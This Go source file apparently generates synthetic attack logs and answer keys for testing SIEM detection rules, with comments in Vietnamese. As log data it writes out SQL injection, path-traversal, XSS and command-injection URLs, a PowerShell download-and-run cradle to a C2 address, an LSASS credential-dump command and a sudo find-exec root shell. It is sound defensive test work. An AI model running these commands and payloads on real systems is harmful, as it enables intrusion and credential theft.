package loggen

import (
	"encoding/base64"
	"fmt"
	"math/rand/v2"
	"strconv"
	"strings"
	"time"
	"unicode/utf16"
)

// Scenario là một kịch bản tấn công. Build trả về TOÀN BỘ chuỗi bản ghi của
// kịch bản, mỗi bản ghi mang thời điểm tương lai (start + độ lệch). Generator
// giữ chúng trong hàng chờ và chỉ phát ra khi tới giờ, nên tấn công trải ra
// theo thời gian thật, xen lẫn traffic bình thường, giống ngoài đời.
//
// Ở đây Scenario là STRUCT chứa một FUNCTION (Build), không phải interface.
// Hàm trong Go là giá trị hạng nhất (first-class) như trong JS: gán vào biến,
// truyền làm tham số, để trong struct được. Khi mỗi "loại" chỉ khác nhau đúng
// một hàm, cách này gọn hơn khai interface cộng bốn struct rỗng.
type Scenario struct {
	Name  string
	Build func(start time.Time, rng *rand.Rand) []Record
	// Answer là đáp án của một đợt: từ đúng các bản ghi Build vừa trả, liệt kê mọi cảnh báo mà luật đi kèm phải ra.
	// Luật ở ngoài danh sách mà kêu là kêu nhầm. Kịch bản mà chưa luật đi kèm nào bắt được thì trả rỗng.
	Answer func(recs []Record) []Detection
}

// Detection là một dòng đáp án: luật Rule phải chỉ ra đúng thực thể Entity.
type Detection struct {
	Rule string
	// Entity là giá trị các trường thực thể của luật, theo thứ tự khai, BỎ source_id: nguồn do bên nhận đặt theo token
	// hay chứng chỉ (INV-03), loggen không biết.
	Entity []string
}

// BadIP là địa chỉ "xấu" của kịch bản bad-ip. Nó thuộc TEST-NET-3 (RFC 5737), dải dành cho tài liệu, nên không danh sách
// thật nào có nó và nó không là máy của ai. Muốn luật ket-noi-ip-xau kêu trên một bản đang chạy thì nạp nó vào bảng
// ip_xau bằng "siemctl lookup load".
const BadIP = "203.0.113.66"

// DefaultScenarios là chín kịch bản tấn công, mỗi kịch bản kèm đáp án cho luật phát hiện. Bốn cái đầu có từ giai đoạn
// đầu, năm cái sau thêm cho việc đo luật đi kèm (mục 3B.9 của kế hoạch 3B).
func DefaultScenarios() []Scenario {
	return []Scenario{
		{Name: "ssh-bruteforce", Build: sshBruteforce, Answer: sshBruteforceAnswer},
		{Name: "port-scan", Build: portScan, Answer: portScanAnswer},
		{Name: "web-attack", Build: webAttack, Answer: bySrcIP("web-chen-ma")},
		{Name: "encoded-powershell", Build: encodedPowershell, Answer: encodedPowershellAnswer},
		{Name: "bad-ip", Build: badIP, Answer: bySrcIP("ket-noi-ip-xau")},
		{Name: "admin-then-clear-logs", Build: adminThenClearLogs, Answer: adminThenClearLogsAnswer},
		{Name: "lsass-dump", Build: lsassDump, Answer: lsassDumpAnswer},
		{Name: "dns-exfil", Build: dnsExfil, Answer: dnsExfilAnswer},
		{Name: "sudo-escalation", Build: sudoEscalation, Answer: sudoEscalationAnswer},
	}
}

// bySrcIP trả đáp án một dòng: luật rule chỉ ra địa chỉ của kẻ tấn công.
func bySrcIP(rule string) func([]Record) []Detection {
	return func(recs []Record) []Detection { return []Detection{{Rule: rule, Entity: []string{recs[0].SrcIP}}} }
}

// ScenarioByName tìm kịch bản theo tên, dùng cho cờ -scenarios.
// Trả về (giá trị, ok) là "comma ok idiom": thay cho việc trả undefined.
func ScenarioByName(name string) (Scenario, bool) {
	for _, s := range DefaultScenarios() {
		if s.Name == name { // name = "port-scan" ⇒ khớp ở lượt thứ hai
			return s, true // Scenario có Name = "port-scan", ok = true
		}
	}
	return Scenario{}, false // name = "unknown" ⇒ không khớp, ok = false
}

// sshBruteforce: một IP ngoài thử mật khẩu dồn dập vào bastion (≈ 1 lần mỗi
// 0,3–1 giây, 20–40 lần). Với xác suất 1/3 kẻ tấn công ĐOÁN TRÚNG và đăng nhập
// được: đây là chuỗi "brute force thành công", mức nghiêm trọng cao nhất.
// Detector đơn giản chỉ đếm số lần sai; detector tốt phải nối được
// "nhiều lần sai rồi một lần đúng từ cùng IP" (tương quan).
func sshBruteforce(start time.Time, rng *rand.Rand) []Record {
	const name = "ssh-bruteforce"
	attacker := externalIP(rng)
	host := hostName("bastion", 1+rng.IntN(2))
	users := []string{"root", "admin", "ubuntu", "deploy", "test"}

	attempts := 20 + rng.IntN(21)
	// make([]Record, 0, n): độ dài 0, SỨC CHỨA n. append sau đó không phải cấp
	// phát lại vùng nhớ. Biết trước số phần tử thì nên làm vậy.
	recs := make([]Record, 0, attempts+1)
	t := start
	for range attempts { // Go 1.22+: lặp đúng `attempts` lần, không cần biến đếm
		t = t.Add(time.Duration(300+rng.IntN(700)) * time.Millisecond) // t = 09:00:00, nếu rút 120 ⇒ 09:00:00.420
		recs = append(recs, Record{
			Time: t, Host: host, App: "sshd", PID: 1000 + rng.IntN(60000),
			Facility: FacilityAuthPriv, Severity: SeverityNotice, Kind: KindSSHD, Scenario: name, SrcIP: attacker,
			Message: fmt.Sprintf("Failed password for %s from %s port %d ssh2",
				oneOf(rng, users), attacker, ephemeralPort(rng)),
		})
	}

	if rng.IntN(3) == 0 {
		t = t.Add(time.Second)
		recs = append(recs, Record{
			Time: t, Host: host, App: "sshd", PID: 1000 + rng.IntN(60000),
			Facility: FacilityAuthPriv, Severity: SeverityInfo, Kind: KindSSHD, Scenario: name, SrcIP: attacker,
			Message: fmt.Sprintf("Accepted password for deploy from %s port %d ssh2", attacker, ephemeralPort(rng)),
		})
	}
	return recs
}

// sshBruteforceAnswer: luật dò mật khẩu luôn kêu (ít nhất 20 lần hỏng); đợt đoán trúng (bản ghi cuối là "Accepted")
// còn phải ra cảnh báo "đăng nhập được sau nhiều lần hỏng".
func sshBruteforceAnswer(recs []Record) []Detection {
	ip := []string{recs[0].SrcIP}
	out := []Detection{{Rule: "do-mat-khau", Entity: ip}}
	if strings.HasPrefix(recs[len(recs)-1].Message, "Accepted ") {
		out = append(out, Detection{Rule: "dang-nhap-duoc-sau-nhieu-lan-hong", Entity: ip})
	}
	return out
}

// portScan: một IP ngoài gõ cửa hàng chục cổng của cùng một máy trong vài
// giây (kiểu nmap SYN scan). Mỗi gói bị firewall chặn và ghi log.
// Dấu hiệu: nhiều dpt KHÁC NHAU, cùng src, cùng dst, trong cửa sổ thời gian ngắn.
func portScan(start time.Time, rng *rand.Rand) []Record {
	attacker := externalIP(rng)
	target := "10.0.0." + fmt.Sprint(1+rng.IntN(20))
	host := hostName("fw", 1)

	// Thứ tự cổng ngẫu nhiên (nmap mặc định cũng xáo trộn), lấy 30–60 cổng.
	ports := []int{
		21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
		1433, 1521, 1723, 2049, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9200, 11211, 27017,
		5000, 5601, 6443, 7001, 8081, 8888, 9000, 9090, 9300, 10250, 15672, 2375, 2181, 4369, 50000,
		161, 389, 636, 873, 1080, 1883, 2222, 3000, 4444, 5672, 5985, 6000, 7077, 8009, 9092,
	}
	rng.Shuffle(len(ports), func(i, j int) { ports[i], ports[j] = ports[j], ports[i] })
	n := 30 + rng.IntN(31)

	recs := make([]Record, 0, n)
	t := start
	for _, dpt := range ports[:n] { // ports[:n] là slice con: n phần tử đầu, KHÔNG sao chép
		t = t.Add(time.Duration(20+rng.IntN(80)) * time.Millisecond) // t = 09:00:00, nếu rút 10 ⇒ 09:00:00.030
		r := firewallRecord(host, cefEvent{
			time: t, sigID: "200", name: "traffic denied", severity: 3, action: "deny",
			src: attacker, spt: ephemeralPort(rng), dst: target, dpt: dpt, proto: "TCP",
		})
		r.Scenario, r.SrcIP = "port-scan", attacker
		recs = append(recs, r) // lượt đầu: [] ⇒ [r], phần tử đầu mang Time = 09:00:00.030
	}
	return recs
}

// portScanAnswer: luật quét cổng chỉ ra địa chỉ quét và máy bị quét. Record không có ô cho máy đích nên đáp án đọc nó từ
// khoá dst của dòng CEF đầu tiên, thay vì thêm một trường chỉ một kịch bản dùng.
func portScanAnswer(recs []Record) []Detection {
	_, rest, _ := strings.Cut(recs[0].Message, " dst=") // "… spt=51514 dst=10.0.0.5 dpt=23 …" ⇒ rest = "10.0.0.5 dpt=23 …"
	target, _, _ := strings.Cut(rest, " ")              // target = "10.0.0.5"
	return []Detection{{Rule: "quet-cong", Entity: []string{recs[0].SrcIP, target}}}
}

// webAttack: công cụ quét tự động (kiểu sqlmap, nikto) gửi payload SQL
// injection, path traversal, XSS vào web. Phần lớn bị chặn (403) hoặc không
// tồn tại (404), vài cái làm server lỗi (500). Một 500 sau payload SQLi là dấu
// hiệu đáng lo: có thể câu SQL đã bị chèn vào thật.
func webAttack(start time.Time, rng *rand.Rand) []Record {
	attacker := externalIP(rng)
	host := hostName("web", 1+rng.IntN(3))
	ua := oneOf(rng, []string{
		"sqlmap/1.8.11#stable (https://sqlmap.org)",
		"Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:007474)",
		"Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))",
	})
	payloads := []string{
		"/products?id=1'%20OR%20'1'='1",
		"/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--",
		"/api/products?category=phone';DROP%20TABLE%20orders;--",
		"/static/../../../../etc/passwd",
		"/download?file=..%2F..%2F..%2Fetc%2Fshadow",
		"/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E",
		"/.env",
		"/.git/config",
		"/wp-login.php",
		"/phpmyadmin/index.php",
		"/actuator/env",
		"/cgi-bin/;cat%20/etc/passwd",
	}

	n := 15 + rng.IntN(16)
	recs := make([]Record, 0, n)
	t := start
	for range n {
		t = t.Add(time.Duration(100+rng.IntN(400)) * time.Millisecond) // t = 09:00:00, nếu rút 50 ⇒ 09:00:00.150
		status, bytes := 404, 153
		switch k := rng.IntN(10); {
		case k < 5:
			status, bytes = 403, 162
		case k == 9:
			status, bytes = 500, 0
		}
		recs = append(recs, Record{
			Time: t, Host: host, App: "nginx",
			Facility: FacilityLocal7, Severity: SeverityInfo, Kind: KindNginx, Scenario: "web-attack", SrcIP: attacker,
			Message: nginxLine(t, attacker, "GET", oneOf(rng, payloads), status, bytes, "-", ua),
		})
	}
	return recs
}

// encodedPowershell: kịch bản mã độc phổ biến nhất trên Windows. Người dùng mở
// file Word có macro ⇒ WINWORD.EXE sinh ra powershell.exe chạy lệnh được mã
// hoá base64 (-enc) để né kiểm tra ⇒ powershell kết nối ra Internet tải mã độc
// tầng hai (Event ID 3).
// Dấu hiệu: tiến trình cha là ứng dụng Office, tiến trình con là shell, tham số
// có -enc/-EncodedCommand và -w hidden.
func encodedPowershell(start time.Time, rng *rand.Rand) []Record {
	const image = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	host := winHost(rng)
	user := oneOf(rng, winUsers)
	c2 := externalIP(rng) // C2: máy chủ điều khiển của kẻ tấn công
	pid := strconv.Itoa(1000 + rng.IntN(30000))

	script := fmt.Sprintf("IEX (New-Object Net.WebClient).DownloadString('http://%s/a.ps1')", c2)
	cmd := `powershell.exe -nop -w hidden -enc ` + encodePowershell(script)

	t1 := start.Add(time.Duration(200+rng.IntN(800)) * time.Millisecond)
	proc := sysmonRecord(t1, host, 1,
		winField{"ProcessId", pid},
		winField{"Image", image},
		winField{"CommandLine", cmd},
		winField{"User", winDomain + `\` + user},
		winField{"ParentImage", `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`},
		winField{"ParentCommandLine", fmt.Sprintf(`"WINWORD.EXE" /n "C:\Users\%s\Downloads\hoa-don-thang-11.docm"`, user)},
		winField{"Hashes", "SHA256=" + fakeHex(rng, 64)},
	)

	t2 := t1.Add(time.Duration(500+rng.IntN(1500)) * time.Millisecond)
	conn := sysmonRecord(t2, host, 3,
		winField{"ProcessId", pid},
		winField{"Image", image},
		winField{"User", winDomain + `\` + user},
		winField{"Protocol", "tcp"},
		winField{"Initiated", "true"},
		winField{"SourceIp", internalIP(rng)},
		winField{"SourcePort", strconv.Itoa(ephemeralPort(rng))},
		winField{"DestinationIp", c2},
		winField{"DestinationPort", "80"},
	)

	recs := []Record{proc, conn}
	for i := range recs {
		recs[i].Scenario, recs[i].User = "encoded-powershell", user
	}
	return recs
}

// encodedPowershellAnswer: lệnh mã hoá, và trình thông dịch do Word sinh ra. Cả hai chỉ ra máy và người.
func encodedPowershellAnswer(recs []Record) []Detection {
	who := []string{recs[0].Host, recs[0].User}
	return []Detection{{Rule: "windows-powershell-ma-hoa", Entity: who}, {Rule: "windows-office-de-tien-trinh", Entity: who}}
}

// encodePowershell mã hoá giống `powershell -EncodedCommand`: chuỗi được đổi
// sang UTF-16LE rồi base64. Chi tiết UTF-16LE hay bị bỏ sót: base64 thẳng chuỗi
// UTF-8 thì PowerShell không chạy được. Analyst SOC giải mã bằng cách ngược lại.
func encodePowershell(s string) string {
	u := utf16.Encode([]rune(s)) // []rune: chuỗi tách thành từng ký tự Unicode
	b := make([]byte, 0, len(u)*2)
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8)) //nolint:gosec // G115: cố ý cắt; little-endian, byte thấp trước
	}
	return base64.StdEncoding.EncodeToString(b)
}

// badIP: một địa chỉ nằm trong danh sách xấu ghé web mấy lần. Từng yêu cầu đều bình thường (GET, 200): chỉ bảng ip_xau
// mới nói được là đáng xem.
func badIP(start time.Time, rng *rand.Rand) []Record {
	host := hostName("web", 1+rng.IntN(3))
	recs := make([]Record, 0, 3+rng.IntN(5))
	t := start
	for range cap(recs) {
		t = t.Add(time.Duration(1+rng.IntN(5)) * time.Second)
		recs = append(recs, Record{
			Time: t, Host: host, App: "nginx",
			Facility: FacilityLocal7, Severity: SeverityInfo, Kind: KindNginx, Scenario: "bad-ip", SrcIP: BadIP,
			Message: nginxLine(t, BadIP, "GET", oneOf(rng, []string{"/", "/login", "/products"}), 200, 612+rng.IntN(4000), "-",
				"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"),
		})
	}
	return recs
}

// adminThenClearLogs: kẻ đã vào được máy chủ Windows tạo một tài khoản, thêm nó vào nhóm Administrators (SID
// S-1-5-32-544), rồi xoá nhật ký Security để giấu dấu vết. Ba sự kiện kênh Security: 4720, 4732, 1102.
func adminThenClearLogs(start time.Time, rng *rand.Rand) []Record {
	host := hostName("srv", 1+rng.IntN(4))
	actor := oneOf(rng, winUsers)
	created := oneOf(rng, []string{"svc-update", "support$", "help-desk2", "sqlbackup"})
	sid := fmt.Sprintf("S-1-5-21-1004336348-1177238915-682003330-%d", 1100+rng.IntN(800))
	subject := []winField{{"SubjectUserName", actor}, {"SubjectDomainName", winDomain}}

	t1 := start.Add(time.Duration(100+rng.IntN(900)) * time.Millisecond)
	add := securityRecord(t1, host, 4720, append([]winField{{"TargetUserName", created}, {"TargetDomainName", winDomain}, {"TargetSid", sid}}, subject...)...)
	add.User = created

	t2 := t1.Add(time.Duration(5+rng.IntN(20)) * time.Second)
	group := securityRecord(t2, host, 4732, append([]winField{
		{"MemberName", "-"},
		{"MemberSid", sid},
		{"TargetUserName", "Administrators"},
		{"TargetDomainName", "Builtin"},
		{"TargetSid", "S-1-5-32-544"},
	}, subject...)...)
	group.User = created

	t3 := t2.Add(time.Duration(20+rng.IntN(60)) * time.Second)
	wipe := winEvent{
		time: t3, computer: host, channel: channelSecurity, provider: providerEventlog, id: 1102, userData: "LogFileCleared",
		fields: subject,
	}.record(KindWindows)
	wipe.User = actor

	recs := []Record{add, group, wipe}
	for i := range recs {
		recs[i].Scenario = "admin-then-clear-logs"
	}
	return recs
}

// adminThenClearLogsAnswer: ba việc, ba luật. Tài khoản mới chỉ ra máy và tên vừa tạo; xoá nhật ký chỉ ra máy và người
// xoá.
func adminThenClearLogsAnswer(recs []Record) []Detection {
	host := recs[0].Host
	return []Detection{
		{Rule: "windows-tao-tai-khoan", Entity: []string{host, recs[0].User}},
		{Rule: "windows-them-quan-tri", Entity: []string{host}},
		{Rule: "windows-xoa-nhat-ky", Entity: []string{host, recs[2].User}},
	}
}

// lsassDump: lấy mật khẩu trong bộ nhớ bằng công cụ có sẵn của Windows. rundll32 gọi hàm MiniDump của comsvcs.dll
// (Sysmon 1), rồi mở lsass.exe với mọi quyền (Sysmon 10, chỉ có khi Sysmon được cấu hình ghi ProcessAccess).
func lsassDump(start time.Time, rng *rand.Rand) []Record {
	const image = `C:\Windows\System32\rundll32.exe`
	host := winHost(rng)
	user := oneOf(rng, winUsers)
	lsassPID := 500 + rng.IntN(300)
	cmd := fmt.Sprintf(`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump %d C:\Users\Public\%s.dmp full`,
		lsassPID, strings.ToLower(fakeHex(rng, 6)))

	t1 := start.Add(time.Duration(200+rng.IntN(800)) * time.Millisecond)
	proc := sysmonRecord(t1, host, 1, sysmonProcess(rng, image, cmd, `C:\Windows\System32\cmd.exe`, user)...)
	t2 := t1.Add(time.Duration(50+rng.IntN(300)) * time.Millisecond)
	open := sysmonRecord(t2, host, 10,
		winField{"SourceImage", image},
		winField{"TargetImage", lsassPath},
		winField{"GrantedAccess", "0x1fffff"},
		winField{"SourceUser", winDomain + `\` + user},
	)

	recs := []Record{proc, open}
	for i := range recs {
		recs[i].Scenario, recs[i].User = "lsass-dump", user
	}
	return recs
}

// lsassDumpAnswer: luật dòng lệnh chỉ ra máy và người; luật truy cập bộ nhớ chỉ ra máy.
func lsassDumpAnswer(recs []Record) []Detection {
	return []Detection{
		{Rule: "windows-lenh-dump-lsass", Entity: []string{recs[0].Host, recs[0].User}},
		{Rule: "windows-doc-lsass", Entity: []string{recs[0].Host}},
	}
}

// dnsExfil: một chương trình trong thư mục tạm đưa dữ liệu ra ngoài qua câu hỏi DNS. Mỗi câu mang một mẩu dữ liệu làm
// nhãn đầu, dài 52 ký tự, dưới một tên miền của kẻ tấn công (example.com, tên dành cho tài liệu).
func dnsExfil(start time.Time, rng *rand.Rand) []Record {
	const alphabet = "abcdefghijklmnopqrstuvwxyz234567" // base32, như các công cụ đào đường hầm DNS hay dùng
	host := winHost(rng)
	user := oneOf(rng, winUsers)
	image := `C:\Users\` + user + `\AppData\Local\Temp\up.exe`

	recs := make([]Record, 0, 25+rng.IntN(20))
	t := start
	for range cap(recs) {
		t = t.Add(time.Duration(500+rng.IntN(2000)) * time.Millisecond)
		label := make([]byte, 52)
		for i := range label {
			label[i] = alphabet[rng.IntN(len(alphabet))]
		}
		r := sysmonRecord(t, host, 22,
			winField{"Image", image},
			winField{"User", winDomain + `\` + user},
			winField{"QueryName", string(label) + ".t.example.com"},
			winField{"QueryStatus", "0"},
		)
		r.Scenario, r.User = "dns-exfil", user
		recs = append(recs, r)
	}
	return recs
}

// dnsExfilAnswer: luật đếm tên miền dài chỉ ra máy.
func dnsExfilAnswer(recs []Record) []Detection {
	return []Detection{{Rule: "dns-du-lieu-qua-ten-mien", Entity: []string{recs[0].Host}}}
}

// sudoEscalation: một web shell chạy dưới tài khoản www-data thử sudo và bị từ chối; sau đó kẻ tấn công chiếm được tài
// khoản triển khai và mở shell root bằng "find -exec". Hai dòng auth.log của sudo.
func sudoEscalation(start time.Time, rng *rand.Rand) []Record {
	host := hostName("web", 1+rng.IntN(3))
	line := func(t time.Time, user, message string) Record {
		return Record{
			Time: t, Host: host, App: "sudo", Facility: FacilityAuthPriv, Severity: SeverityNotice, Kind: KindLinuxAuth,
			Scenario: "sudo-escalation", User: user, Message: message,
		}
	}
	t1 := start.Add(time.Duration(200+rng.IntN(800)) * time.Millisecond)
	denied := line(t1, "www-data", fmt.Sprintf(
		"www-data : command not allowed ; TTY=pts/%d ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/bash", rng.IntN(4)))
	t2 := t1.Add(time.Duration(30+rng.IntN(120)) * time.Second)
	shell := line(t2, "deploy", fmt.Sprintf(
		"deploy : TTY=pts/%d ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ; -quit", rng.IntN(4)))
	return []Record{denied, shell}
}

// sudoEscalationAnswer: lần bị từ chối chỉ ra www-data, lần mở shell chỉ ra deploy.
func sudoEscalationAnswer(recs []Record) []Detection {
	return []Detection{
		{Rule: "sudo-khong-duoc-phep", Entity: []string{recs[0].User}},
		{Rule: "linux-sudo-shell", Entity: []string{recs[1].User}},
	}
}
